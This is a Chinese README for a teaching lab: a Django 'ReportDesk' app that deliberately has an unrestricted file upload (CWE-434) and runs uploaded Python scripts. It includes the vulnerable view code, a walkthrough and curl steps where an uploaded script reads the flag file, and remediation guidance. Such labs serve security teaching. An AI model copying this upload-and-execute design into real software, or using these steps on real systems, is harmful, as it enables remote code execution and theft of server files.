# 文件上传（Python · Django · Gunicorn）

> CNS-A 题强化版 · 组员1 靶场场景 #3 · `file-upload-python-django`
>
> **教学靶场声明**：本场景的应用**故意存在不受限文件上传（CWE-434）漏洞**，并允许上传的 Python 处理器在服务端执行。仅用于本地隔离环境中的网络安全教学与演练，禁止部署到公网或任何生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `file-upload-python-django` |
| 漏洞类别 | 不受限文件上传（Unrestricted File Upload），**CWE-434**，`meta.json` 标记为 **A06:2025** |
| 技术栈 | Python 3.12.16 · Django **5.2.20（LTS）** · Gunicorn 27.0.1（gthread）· WhiteNoise 6.12.0 · SQLite |
| 难度 | ★★（medium） |
| 应用端口 | 容器内 `8000`；compose 默认 `HOST_PORT=8000`，本次验证使用 `HOST_PORT=18003` |
| 容器形态 | **单容器**，统一入口 `docker-compose.yml` |
| 内存 / CPU 限制 | `512m` / `1.0`，`pids_limit: 256`，非 root 运行（uid/gid `10001(reportdesk)`） |
| flag 位置 | 容器内 `/app/flag`（权限 `400`，属主 `reportdesk`，不在 `/static` 或 `/app/data` 中）；由入口脚本从环境变量 `FLAG` 写入，未注入时回退镜像内 `flag.txt` |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `POST /upload/` 只检查请求中带有文件，不限制后缀、MIME 或内容；`.py` 文件被识别为「报表处理器」，`POST /files/<id>/run/` 用 `sys.executable` 子进程执行上传脚本（5 秒超时），脚本可读取 `/app/flag` 并输出到结果页 |
| 修复对照 | 上传白名单与内容校验 + **不在服务端执行用户上传的代码** + 独立低权限沙箱/预置签名处理器 + Flag 与不可信代码隔离 |

### 界面风格

应用是虚构的内部 **ReportDesk 报表工作台**：上传 CSV 数据文件后可列表查看并预览前几行；上传 Python「报表处理器」后可点击「生成报表」，在结果页查看标准输出、错误输出、耗时与状态。页面使用与 SQL、XSS 场景一致的浅色简洁样式（`#f4f6f9` 背景、白色卡片、蓝色主按钮），**所有界面文案为中文**。

首页只展示业务工作台内容：上传表单、数据文件列表与预览、报表处理器列表、最近生成的报表。**不显示**题面、难度、分值、Hint、CWE/OWASP 标签、Flag 提交表单或任何「这是漏洞」的提示；`/verify` 仅作为平台/脚本调用的 JSON 接口存在，页面上没有链接。题目说明、Hint 与「提交 Flag」由 `fd` 平台承载。

![ReportDesk 报表工作台](docs/evidence/01-reportdesk-workspace.png)

本场景的自动化证据为 [`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt) 与 [`verification-report.md`](docs/evidence/verification-report.md)。

---

## 二、交付物清单

```
challenges/file-upload-python-django/
├── Dockerfile                       # python:3.12-slim + 锁定依赖 + 非 root 运行
├── docker-compose.yml               # 统一调度入口（服务名 app，FLAG 注入，512m 限制）
├── .dockerignore
├── .gitignore
├── meta.json                        # 场景元数据（保留 id / category / owasp，补充 cwe）
├── flag.txt                         # 开发默认 flag（生产由调度器通过 FLAG 覆盖）
├── README.md                        # 本文档
├── docker/
│   └── entrypoint.sh                # 写入 Flag → SQLite migrate → exec Gunicorn
├── src/                             # Django 工程（容器内工作目录 /app）
│   ├── manage.py
│   ├── requirements.txt             # 全部依赖锁定到具体版本
│   ├── reportdesk/
│   │   ├── __init__.py
│   │   ├── settings.py              # Django 5.2 LTS 配置
│   │   ├── urls.py
│   │   └── wsgi.py
│   └── reports/
│       ├── __init__.py
│       ├── apps.py
│       ├── flag.py                  # 只读 /app/flag，带进程内缓存
│       ├── models.py                # UploadedFile / ReportRun
│       ├── processing.py            # 文件分类、CSV 预览、子进程执行处理器
│       ├── views.py                 # 工作台、上传、运行、结果、healthz、verify
│       ├── migrations/
│       │   ├── __init__.py
│       │   └── 0001_initial.py
│       ├── templates/reports/
│       │   ├── base.html
│       │   ├── dashboard.html
│       │   ├── message.html
│       │   └── result.html
│       └── static/reports/
│           └── style.css
├── scripts/
│   └── smoke_test.py                # 仅标准库的端到端冒烟测试（26 项断言）
└── docs/evidence/
    ├── smoke-test-output.txt        # 实际运行输出（26/26）
    └── verification-report.md       # 验证报告
```

`meta.json` 关键字段（完整内容见文件）：

```json
{
  "id": "file-upload-python-django",
  "name": "文件上传（Python/Django）",
  "category": "文件上传",
  "owasp": "A06:2025",
  "cwe": "CWE-434",
  "techStack": {"language": "Python", "framework": "Django", "server": "Gunicorn"},
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 8000,
  "memoryLimit": "512m",
  "flagType": "env",
  "verifyPath": "/verify",
  "difficulty": "medium",
  "timeoutMinutes": 30
}
```

`hint` 已同步为「报表工作台上传接口对文件类型和后缀的校验不够严格，尝试让服务端执行你上传的内容。」，与场景实现一致；`id`、`category`、`owasp` 保持原值，另补充了 `cwe: CWE-434`。

---

## 三、架构与启动流程

```
┌──────────────────── 单个 Docker 容器 cns-file-upload-app-1（非 root 10001，mem 512m）────────────────────┐
│                                                                                                       │
│  0.0.0.0:8000  Gunicorn 27（gthread，2 workers × 2 threads）                                            │
│                         │                                                                             │
│                         ▼                                                                             │
│              Django 5.2.20 LTS + WhiteNoise（仅 /static/）                                              │
│                ├─ GET  /                     ReportDesk 工作台（数据预览 / 处理器列表 / 最近报表）        │
│                ├─ POST /upload/              只检查是否带文件 → 随机名保存到 /app/data/files/            │
│                ├─ POST /files/<id>/run/      用 sys.executable 子进程执行上传的 .py（5s 超时）            │
│                ├─ GET  /runs/<id>/           展示 stdout / stderr / 状态 / 耗时                          │
│                ├─ GET  /healthz              {"status":"UP","app":"ReportDesk"}                         │
│                └─ POST /verify               hmac.compare_digest(输入, /app/flag)，只回布尔值              │
│                                                                                                       │
│  /app/data/                SQLite（db.sqlite3）+ files/（上传文件，0600）+ tmp/   ── 属主 reportdesk      │
│  /app/flag                 运行时 Flag（0400，属主 reportdesk，不在静态/媒体目录）                        │
│  /app/flag.txt             镜像内置开发默认 Flag（0400，仅开发回退；不对外提供）                          │
│  /app 其余源码与模板           root 所有、对应用用户只读                                                  │
│                                                                                                       │
│  entrypoint.sh（以 uid 10001 运行）：读取 FLAG → 写入 /app/flag → unset FLAG → migrate → exec gunicorn   │
└───────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

`docker/entrypoint.sh` 启动顺序：

1. 读取环境变量 `FLAG`；若为空则回退读取镜像内 `/app/flag.txt`（仅开发用）。仅去掉首尾换行/回车，**不打印内容**。
2. 将值写入 `/app/flag`（先 `chmod 600` 再写入，最后 `chmod 400`），随后 `unset FLAG FLAG_VALUE`；运行中的 Gunicorn 进程环境里不再有 `FLAG`，上传脚本也不能直接从环境变量继承它。
3. `mkdir -p /app/data/files /app/data/tmp`，执行 `python manage.py migrate --noinput` 初始化/升级 SQLite（幂等）。
4. `exec gunicorn reportdesk.wsgi:application --bind 0.0.0.0:8000 --workers 2 --threads 2 --timeout 30 --graceful-timeout 10 --access-logfile - --error-logfile -`，Gunicorn 作为 PID 1 接收 SIGTERM 并优雅退出。

镜像构建要点（`Dockerfile`）：

- 基础镜像 `python:3.12-slim`，`pip install` 使用 `src/requirements.txt` 的全量锁定版本（Django 5.2.20、gunicorn 27.0.1、whitenoise 6.12.0、asgiref 3.14.0、sqlparse 0.6.1），带 5 次重试。
- 构建期执行 `collectstatic`，仅收集 `reports/static/` 下的样式文件到 `/app/staticfiles`（1 个文件）。
- 创建系统用户 `reportdesk`（uid/gid 10001，无登录 shell）。`/app/data`、`/home/reportdesk`、`/app/flag`、`/app/flag.txt` 归 `reportdesk`；其余 `/app` 代码与模板保持 **root 只读**。
- 不复制 `docs/`、`scripts/`、`README.md` 等非运行文件（见 `.dockerignore`）；`flag.txt` 仅作为开发回退复制进镜像。

文件处理逻辑：

1. 上传：`request.FILES.get("file")` 存在即保存；原始文件名仅用于展示，磁盘名为 `files/<uuid4>.<清洗后的后缀>`；`kind` 由后缀决定（`.py` → `processor`，`.csv` → `data`，其余 → `other`）。
2. CSV 预览：按 UTF-8（含 BOM）/GB18030 尝试解码，最多读取 64KB，展示最多 5 行数据、8 列；由 Django 模板自动转义单元格内容，不执行任何内容。
3. 运行处理器：仅 `kind=processor` 可运行。`processing.run_processor()` 以 `[sys.executable, "-I", "-u", script_path]` 启动新会话子进程，工作目录为临时空目录，环境变量仅保留 `PATH/HOME/TMPDIR/LANG/PYTHONIOENCODING/PYTHONDONTWRITEBYTECODE`；stdout/stderr 重定向到临时文件，**5 秒超时后 `killpg(SIGKILL)`**；输出读取上限 64KB。**该子进程与 Web 应用同一 uid，可读取 `/app/flag`——这是本场景故意保留的漏洞链。**
4. 上传后无需人工重启：文件已落盘且数据库记录已提交，下一次请求即可运行；`run` 请求阻塞至处理器结束（或 5 秒超时）后 302 跳转到结果页。

---

## 四、快速开始

在场景目录 `challenges/file-upload-python-django/` 下执行（Windows PowerShell）：

```powershell
# 构建并启动（默认宿主端口 8000；首次构建需要访问 PyPI 安装锁定依赖）
docker compose -p cns-file-upload up -d --build

# 查看状态与日志
docker compose -p cns-file-upload ps
docker compose -p cns-file-upload logs -f app

# 浏览器访问
# http://127.0.0.1:8000

# 健康检查
curl.exe -sS http://127.0.0.1:8000/healthz
# {"status": "UP", "app": "ReportDesk"}

# 停止并销毁实例（上传文件、SQLite 记录随容器一并删除）
docker compose -p cns-file-upload down
```

本次验证使用的宿主端口是 `18003`：

```powershell
$env:HOST_PORT = '18003'
docker compose -p cns-file-upload up -d --build
docker compose -p cns-file-upload ps
# cns-file-upload-app-1   ...   Up ... (healthy)   0.0.0.0:18003->8000/tcp
curl.exe -sS http://127.0.0.1:18003/healthz
Remove-Item Env:HOST_PORT
```

Linux / Git Bash / WSL 等价命令：

```bash
HOST_PORT=18003 docker compose -p cns-file-upload up -d --build
curl -sS http://127.0.0.1:18003/healthz
```

> Docker 首次构建需要拉取 `python:3.12-slim` 基础镜像并访问 PyPI；本机 `python:3.12-slim` 已在本地，`pip install` 从 PyPI 成功下载了 8.3MB 的 Django wheel。Dockerfile 未使用 `# syntax=` 前端指令，避免额外从 Docker Hub 拉取构建前端（本机首次尝试因该拉取超时失败，移除后构建成功）。

### 4.1 注入自定义 Flag（调度器等价操作）

```powershell
$env:FLAG = 'flag{my-unique-file-upload-flag}'
$env:HOST_PORT = '18013'          # 可选：多实例时改宿主端口
docker compose -p my-file-upload up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
FLAG='flag{my-unique-file-upload-flag}' HOST_PORT=18013 docker compose -p my-file-upload up -d --build
```

入口脚本以 `FLAG` 为准，将实例自己的值写入 `/app/flag`；上传的处理器读取该文件并输出。开发默认值为 `flag{dev_file_upload_python_django_2026}`（与 `flag.txt` 一致）。

### 4.2 给调度器的对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | compose service `app`；镜像 `cns-range/file-upload-python-django:latest` |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | compose **未设置** `container_name`，不同 `-p` 项目名可并发启动；已实测 A（18003）与 B（18013）并存 |
| Flag 注入 | 环境变量 `FLAG=<唯一值>`（`meta.flagType=env`）；入口脚本启动时写入 `/app/flag`，不打印到日志 |
| 端口 | 容器内 `8000`；`HOST_PORT` 覆盖宿主端口（`HOST_PORT=0` 由 Docker 随机分配）；最终以 `meta.appPort` 为准 |
| 通关校验 | `POST /verify`，`Content-Type: application/json`，`{"flag":"提交值"}` → `{"passed":true|false}` |
| 健康检查 | `GET /healthz` 返回 200 `{"status":"UP","app":"ReportDesk"}`；compose 已内置 healthcheck（python urllib） |
| 资源限制 | compose 已设置 `mem_limit: 512m`、`cpus: 1.0`、`pids_limit: 256`、`user: "10001:10001"`、`no-new-privileges:true` |
| 数据生命周期 | 上传文件、运行记录、SQLite 均在容器可写层 `/app/data`，无命名卷；`docker compose down` 后清空，`restart` 保留。平台通关记录由平台侧保存 |
| 认证 | 本地教学演示不设登录，每个用户/实例应由调度器独立分配；见第十节边界说明 |

> 说明：即使未传 `FLAG`，compose 也会给开发默认值（与 `flag.txt` 一致）；生产调度必须显式注入唯一值，不能依赖默认值。使用 `docker compose restart` 时会重新执行入口脚本并采用容器创建时的环境变量；若需更换 Flag，请用新的 `FLAG` 值重新创建容器（`up -d --force-recreate`）或新项目。

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | ReportDesk 中文工作台。含「上传数据文件」（`accept=".csv"`）与「上传报表处理器」（`accept=".py"`）两个表单；数据文件列表与预览；报表处理器列表与「生成报表」按钮；最近生成的报表。无题目/Hint/Flag 表单 |
| POST | `/upload/` | `multipart/form-data`，字段名 `file`。**只检查文件是否存在**，不校验后缀/MIME/内容。成功 `302 → /?uploaded=1#files`；缺失文件 `400` HTML 提示「请选择要上传的文件后再提交。」。视图豁免 CSRF |
| POST | `/files/<id>/run/` | 无请求体。仅当该文件 `kind=processor`（上传文件名为 `.py` 后缀）时执行；成功创建 `ReportRun` 并 `302 → /runs/<run_id>/`；非处理器 `400` HTML；不存在 `404`。视图豁免 CSRF |
| GET | `/runs/<id>/` | 报表生成结果页，展示处理器名、生成时间、耗时、状态（成功/失败/超时）与转义后的 stdout / stderr。输出最长 64KB（超出截断并提示） |
| GET | `/healthz` | `200 {"status":"UP","app":"ReportDesk"}`；不含 Flag、路径、版本等敏感信息 |
| POST | `/verify` | **通关校验**：JSON `{"flag":"..."}` → `200 {"passed":true|false}`。缺失/非字符串/空串/错误值一律 `false`；与 `/app/flag` 做 `hmac.compare_digest` 比较；非 POST 返回 `405 {"passed":false}`；不回显期望值。视图豁免 CSRF |

**CSRF 说明**：Django 的 `CsrfViewMiddleware` 仍然启用，页面表单也带有 `{% csrf_token %}`；为便于平台与仅用 Python 标准库的测试脚本稳定调用，`POST /upload/`、`POST /files/<id>/run/`、`POST /verify` 三个状态变更端点使用了 `@csrf_exempt`。这是本地课程演示的简化选择，不是本场景要教学的漏洞；真实部署应保留并校验 CSRF Token（或使用同源 JSON API + 自定义头）。

**HTML 转义**：工作台、结果页、错误页的全部动态文本（文件名、CSV 单元格、stdout、stderr）均通过 Django 模板自动转义输出，不使用 `|safe`/`mark_safe`。

上传示例（PowerShell，`sales.csv` 可以是任意 CSV）：

```powershell
$base = 'http://127.0.0.1:18003'
curl.exe -sS -o NUL -w "%{http_code} -> %{redirect_url}`n" -F "file=@sales.csv" "$base/upload/"
# 302 -> http://127.0.0.1:18003/?uploaded=1#files
```

`/verify` 示例（PowerShell）：

```powershell
$base = 'http://127.0.0.1:18003'
$body = @{ flag = 'wrong' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed": false}

$body = @{ flag = 'flag{dev_file_upload_python_django_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed": true}
```

```bash
# Bash / Git Bash
curl -s -X POST http://127.0.0.1:18003/verify -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_file_upload_python_django_2026}"}'
```

> PowerShell 5.1 中不要用 `curl.exe -d '{"flag":"..."}'` 直接拼 JSON（内部双引号可能被吞导致 400）；请使用 `Invoke-WebRequest` 的 `-Body` 或上面的 `ConvertTo-Json` 写法。Linux/Git Bash 下 `curl -d` 正常。

标准库冒烟测试：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18003 --expected-flag "flag{dev_file_upload_python_django_2026}"
```

脚本仅用 Python 标准库（`urllib`、`json`、`multipart` 手工构造），默认 `--base-url http://127.0.0.1:8000`；不传 `--expected-flag` 时仍会从漏洞结果中提取 `flag{...}` 并调用 `/verify` 验证。测试在已有或干净实例上都能重复运行，结果见第七节。

---

## 六、漏洞说明

应用是一个虚构的内部「ReportDesk 报表工作台」：业务数据用 CSV 上传预览；「自定义报表处理器」允许业务方上传 Python 脚本，在生成报表时执行并查看输出。全部代码为本场景独立编写。

### 6.1 不受限文件上传（核心漏洞，CWE-434）

位置：`src/reports/views.py` 的 `upload_file()`。

```python
@csrf_exempt
@require_POST
def upload_file(request):
    # 故意保留的漏洞：只检查请求中带有文件，不校验扩展名、MIME 类型或文件内容
    upload = request.FILES.get("file")
    if upload is None:
        return render(request, "reports/message.html", {...}, status=400)
    original_name = os.path.basename(upload.name or "")[:255] or "未命名文件"
    kind = classify_upload(original_name)      # 仅按后缀分类，不做安全校验
    UploadedFile.objects.create(
        original_name=original_name, file=upload, kind=kind, size=upload.size or 0
    )
    return redirect(f"{reverse('dashboard')}?uploaded=1#files")
```

- 上传接口接受的唯一「校验」是文件字段存在；`.py`、`.csv`、`.txt`、`.sh` 等任意后缀与内容都会保存到 `/app/data/files/`，文件名随机化但扩展名保留。
- 前端 `accept=".py"` / `accept=".csv"` 只是浏览器选择文件的提示，不是服务端限制；`/upload/` 可被任意 HTTP 客户端直接调用，甚至可以绕过页面直接上传。
- 「上传数据文件」与「上传报表处理器」两个表单提交到同一端点；服务端按文件名后缀决定 `kind`，所以用哪个表单上传 `payload.py` 都会进入「报表处理器」列表。

### 6.2 上传的脚本被服务端执行

位置：`src/reports/views.py` 的 `run_file()` 与 `src/reports/processing.py` 的 `run_processor()`。

```python
if upload.kind != KIND_PROCESSOR:
    return render(request, "reports/message.html", {...}, status=400)
result = run_processor(upload.path)

# processing.py（节选）
proc = subprocess.Popen(
    [sys.executable, "-I", "-u", str(script_path)],
    cwd=str(work), env=env, stdin=subprocess.DEVNULL,
    stdout=out_handle, stderr=err_handle, start_new_session=True,
)
proc.wait(timeout=RUN_TIMEOUT_SECONDS)      # 5 秒
```

工作台为 `.py` 文件显示「生成报表」按钮，点击后服务端用 Python 解释器执行该上传文件，并把 stdout 返回在 `/runs/<id>/` 页面的「标准输出」中。`-I`、最小环境变量、临时工作目录与 5 秒超时只是运行参数，**不是安全沙箱**：子进程与 Web 应用同为 uid `10001`，可读取 `/app/flag`。因此攻击者在 `payload.py` 中写入 `print(open("/app/flag").read())`，运行结果页即回显 Flag。

这条链就是本场景的预期通关路径：**任意文件上传 → 上传可执行处理器 → 服务端执行 → 读取 Flag 文件 → stdout 回显**。只有执行上传的脚本后 Flag 才会出现；只上传不运行、查看首页、请求 `/healthz`、访问 `/verify`、查看静态文件都不会得到 Flag。

### 6.3 Flag 的存放与暴露面

- 期望 Flag 仅存于 `/app/flag`（运行时由入口脚本根据 `FLAG` 写入，权限 `0400`，属主 `reportdesk`）；`/app/data`、`/app/staticfiles`、模板、数据库均不保存 Flag。
- 容器以非 root 用户 `10001` 运行；`/app` 代码、模板、静态文件为 root 只读；只有 `/app/data`、`/app/flag`、`/home/reportdesk` 归 `reportdesk`。
- 入口脚本在写入 `/app/flag` 后 `unset FLAG`，经实际检查 Gunicorn 主进程 `/proc/1/environ` 中无 `FLAG=`；子进程环境也不含它。应用日志与 Gunicorn access log 中均不打印 Flag（已实测扫描无匹配）。
- `/app/flag.txt` 是镜像构建时复制的开发默认值，仅用于未注入 `FLAG` 时的回退；它不通过任何 Web 路由提供。注入自定义 `FLAG` 时，实际生效的是 `/app/flag` 中的新值，而不是 `/app/flag.txt`。
- `/verify` 只返回布尔值，不返回期望 Flag，也不因错误输入泄露长度/内容；`/healthz` 只有状态与应用名。

### 6.4 正常功能边界

- 仅 `kind=processor`（文件名为 `.py` 后缀）的文件可被「生成报表」执行；CSV 只能预览，其他后缀只会列入「其他文件」，没有运行入口；直接对 CSV 的 id 调用 `/files/<id>/run/` 返回 400。这是业务分类，不是安全修复：攻击者只需上传 `.py` 即可进入可执行分支。
- CSV 预览把内容作为文本解析并用模板自动转义渲染；冒烟测试上传的 `<script>alert('report')</script>` 单元格只会显示为转义文本，不会执行。

---

## 七、攻击步骤（已实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:18003`（或你的实例地址），看到浅色的 **ReportDesk 报表工作台**：上传数据文件 / 上传报表处理器两个卡片，以及数据文件、报表处理器、最近生成的报表列表。页面上没有任何题面、Hint 或 Flag 输入框。
2. 准备一个 Python 文件，例如 `weekly_digest.py`，内容为：

   ```python
   print(open("/app/flag", encoding="utf-8").read())
   ```

3. 在「上传报表处理器」卡片选择该文件，点击「上传处理器」。页面跳回工作台并提示「文件已上传，可在下方列表中查看。」；「报表处理器」列表出现 `weekly_digest.py` 及「生成报表」按钮。此时首页与页面源码中都没有 Flag。
4. 点击该文件对应的「生成报表」按钮。浏览器跳转到 `http://127.0.0.1:18003/runs/<报表ID>/`，结果页「标准输出」显示当前实例的 Flag（默认开发值为 `flag{dev_file_upload_python_django_2026}`；调度器注入时为其自定义值）。
5. 将读到的 Flag 提交到 `fd` 平台（平台后端会调用实例 `POST /verify`）；本地独立运行时可直接调用 `/verify`，返回 `{"passed":true}` 即通关。

> 也可以把 `weekly_digest.py` 通过「上传数据文件」表单上传：浏览器只根据 `accept` 过滤选择，而服务端不校验，文件仍按后缀归类为「报表处理器」。直接构造 `POST /upload/` 同样可行。

### 7.2 命令行复现（PowerShell）

```powershell
$base = 'http://127.0.0.1:18003'

# 1) 上传处理器（Location 应为 /?uploaded=1#files）
curl.exe -sS -D - -o NUL -F "file=@weekly_digest.py;filename=weekly_digest.py" "$base/upload/"

# 2) 在首页 HTML 中找到 weekly_digest.py 对应的表单 action，例如 /files/2/run/
curl.exe -sS "$base/" | Select-String -Pattern 'weekly_digest.py' -Context 0,14

# 3) 触发运行（把 <处理器ID> 替换为上一步看到的 id；Location 应为 /runs/<报表ID>/）
curl.exe -sS -X POST -D - -o NUL "$base/files/<处理器ID>/run/"

# 4) 打开结果页，标准输出 <pre> 中即当前 Flag
curl.exe -sS "$base/runs/<报表ID>/"

# 5) 本地校验（把 Flag 换成上一步读到的值）
$body = @{ flag = 'flag{dev_file_upload_python_django_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed": true}
```

Linux / Git Bash 下 `curl -sS -F "file=@weekly_digest.py" http://127.0.0.1:18003/upload/` 的上传与运行步骤相同；`<处理器ID>` 可在首页 HTML 的 `action="/files/<id>/run/"` 中查到。

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18003 --expected-flag "flag{dev_file_upload_python_django_2026}"
```

仅使用 Python 标准库，共 **26 项断言，实测 26/26 通过**，覆盖：

- `/healthz` 200/UP、首页为中文 ReportDesk 工作台且无题目/Hint/Flag/verify 入口、样式表可正常加载、首页与健康检查不泄露 Flag；
- 上传 CSV → 列表展示原始文件名 → 预览表头和数据行 → `<script>` 单元格被转义；缺失文件上传返回 400；
- 上传 `.py` → 列表出现「生成报表」→ 仅上传时页面无 Flag → `/media/...` 404 不直接提供上传文件；
- 正常处理器运行成功、结果页显示其 stdout 且不含 Flag；
- 漏洞处理器点击运行 → 302 到结果页 → 200 且 `<pre>` 中 stdout 含 Flag → 与 `--expected-flag` 相等；
- `/verify` 对错误、缺失、空 Flag 均返回 `passed:false`，对漏洞取得的 Flag 返回 `passed:true`；
- CSV 不能被 `/files/<id>/run/` 执行（400），漏洞利用后正常 CSV 预览仍可用。

真实运行输出已存档于 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)，完整环境、请求/响应摘要与自定义 Flag 隔离结果见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

---

## 八、修复对照

| 漏洞成因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| `/upload/` 不校验文件类型与内容，允许上传 `.py` 等可执行文件 | **白名单 + 内容校验**：仅允许业务所需类型（CSV），校验扩展名、MIME、文件头/可解码性，限制大小，随机名、存放在不可执行且非静态目录 | `ALLOWED_EXT = {".csv"}`，后缀不在白名单直接 400；用 `csv.reader` 试解析确认是 CSV；保存为随机名并加 `Content-Disposition: attachment`（若需下载） |
| 服务端直接执行上传的 `.py` 文件，任意上传即可能代码执行 | **不要执行不可信上传内容**：删除「上传 Python 脚本并在 Web 进程执行」能力；需要自定义报表时使用预置/已审核并签名的处理器，或受限 DSL/模板 | 处理器由管理员预置并只读挂载；用户只能上传数据；运行前校验处理器签名/哈希，用户数据只作为参数传入 |
| 上传脚本与 Web 应用同权限，可读 `/app/flag` | **沙箱与权限隔离**：若必须运行用户代码，使用独立低权限容器/进程，seccomp/AppArmor、只读根文件系统、无网络、CPU/内存/超时限制，且**不挂载 Flag 和数据库**；Flag 放在校验服务中 | Flag 仅由独立 `verify` 服务持有；处理器沙箱内不存在 `/app/flag`；Web 应用也不保存 Flag |
| 单容器内 `/verify` 与上传执行共存，代码执行即可读 Flag | 将「Flag 读取/校验」与「不可信代码执行」拆分成不同信任域；Flag 读取使用独立服务或只向验证接口提供摘要/哈希 | Web 应用不读取 Flag；`POST /verify` 由独立服务校验用户提交值（或保存哈希），上传执行环境无任何 Flag 访问 |
| 本地演示无认证、CSRF 豁免 | 真实部署加登录、按用户/租户隔离上传与运行记录；恢复 CSRF 校验，限制上传速率与总配额 | 保留 `CsrfViewMiddleware`，移除状态变更端点的 `@csrf_exempt`；增加权限检查与审计日志 |
| 输出/错误直接回显，可能泄露内部信息 | 输出限额、错误收敛到通用文案、详细错误写内部日志 | 本场景已有 64KB 截断与 5 秒超时；修复版应进一步限制返回内容，不把 stderr 原样展示给普通用户 |

### 8.1 上传接口修复示例

```python
# 修复思路：只接受 CSV，并在服务端验证内容；不要依赖前端的 accept 属性
ALLOWED_EXTENSIONS = {".csv"}
MAX_UPLOAD_BYTES = 2 * 1024 * 1024

def safe_upload(request):
    upload = request.FILES.get("file")
    if upload is None:
        return HttpResponseBadRequest("请选择要上传的文件")
    if Path(upload.name).suffix.lower() not in ALLOWED_EXTENSIONS:
        return HttpResponseBadRequest("仅支持 CSV 数据文件")
    if upload.size > MAX_UPLOAD_BYTES:
        return HttpResponseBadRequest("文件过大")
    # 进一步校验内容：尝试按 UTF-8/GB18030 解码并用 csv.reader 解析，
    # 同时校验真实内容类型（magic/文件头）；任何失败都拒绝。
    # 保存到静态目录之外、使用随机文件名与 0600 权限。
```

### 8.2 处理器执行修复示例

```python
# 删除“执行用户上传的 .py”这条路径：
# - 报表处理器只能是管理员预置在镜像/只读卷中的可信脚本；
# - 用户上传的文件一律视为数据（附件），不进入解释器执行分支；
# - 若确需执行用户定义逻辑，放入独立审批流程 + 受限 DSL，
#   或放入无网络、无 Flag、只读根文件系统、低权限的独立沙箱服务，
#   并设置 CPU/内存/进程数/时间/输出上限。
```

### 8.3 修复后的回归验证建议

- 上传 `payload.py`、`payload.php`、`payload.sh` 应被 400 拒绝，且首页不出现可运行入口。
- 即使直接向 `/files/<id>/run/` 发送 POST，也只能得到 400/403/404，不执行任何用户上传内容。
- 正常 CSV 上传、列表与预览仍可用，HTML 转义保持生效。
- 上传或运行任何文件、请求 `/healthz`、`/verify`、静态文件，都不应返回或泄露 Flag。
- 现有漏洞版 `smoke_test.py` 断言的是「漏洞可利用」，修复后应改为断言上述攻击被拦截；本次交付保留漏洞版本用于教学，修复示例仅作文档对照。

---

## 九、验证记录

测试环境：Windows 11 宿主机 · Docker 29.10.2（Docker Desktop，Linux 容器）· Docker Compose v5.8.1 · 镜像基础 `python:3.12-slim`（Python 3.12.16）· Django 5.2.20 · Gunicorn 27.0.1 · WhiteNoise 6.12.0 · 宿主测试 Python 3.14.7（仅标准库）。完整证据见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 结果 |
|---|---|
| 镜像构建 | ✅ `cns-range/file-upload-python-django:latest`，243MB；最终镜像 ID `f1ce50be9ed4`；`pip install` 5 个锁定依赖成功，`collectstatic` 收集 1 个样式文件 |
| 启动命令与容器 | ✅ `HOST_PORT=18003 docker compose -p cns-file-upload up -d --build`；容器 `cns-file-upload-app-1`，约 10 秒内 `healthy`，端口 `0.0.0.0:18003->8000/tcp` |
| 运行用户与资源 | ✅ Gunicorn master/worker 均为 uid/gid `10001(reportdesk)`；`mem_limit=536870912`、`nanoCpus=1000000000`、`pids_limit=256`、`no-new-privileges:true`、`restart=no` |
| 内存占用（512m 限制） | ✅ 完整冒烟测试后 cgroup v2 `memory.peak=103,407,616` 字节 ≈ **98.6 MiB**；`memory.events` 中 `max/high/oom/oom_kill` 均为 0；空闲 `docker stats` 约 83.7MiB |
| 首页与文案 | ✅ 标题「工作台 · ReportDesk」，仅业务工作台内容，中文界面；HTML 不含题目、挑战、Hint、flag、CWE/OWASP、漏洞、分值、verify 等字样 |
| 正常功能 | ✅ CSV 上传 302 → 列表显示原名 → 预览表头/数据 → `<script>` 单元格被 HTML 转义；正常 `.py` 处理器运行返回「报表处理器运行正常」 |
| 上传校验 | ✅ 缺失文件 POST `/upload/` 返回 400；不限制 `.py` 上传（漏洞点）；上传后 `/media/weekly_digest.py` 返回 404 |
| 漏洞链 | ✅ 上传 `weekly_digest.py` → 302 → 工作台出现「生成报表」(/files/2/run/) → 仅上传时页面无 Flag → POST 运行 302 `/runs/2/` → 结果页 stdout 返回 `flag{dev_file_upload_python_django_2026}` |
| `/verify` | ✅ 错误/缺失/空值 → `200 {"passed": false}`；漏洞取得的 Flag → `200 {"passed": true}` |
| 非处理器文件 | ✅ POST `/files/1/run/`（CSV）→ 400「该文件不是报表处理器，无法生成报表。」；不返回 Flag |
| Flag 暴露面 | ✅ `/app/flag` 权限 `0400`、属主 `reportdesk`；`/app/flag.txt` 为开发回退（`0400`）；Gunicorn PID 1 环境无 `FLAG=`；日志无 `flag{` 匹配；`/healthz` 与初始页面无 Flag |
| 自动冒烟测试 | ✅ **26/26 通过**，退出码 0；输出存档于 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt) |
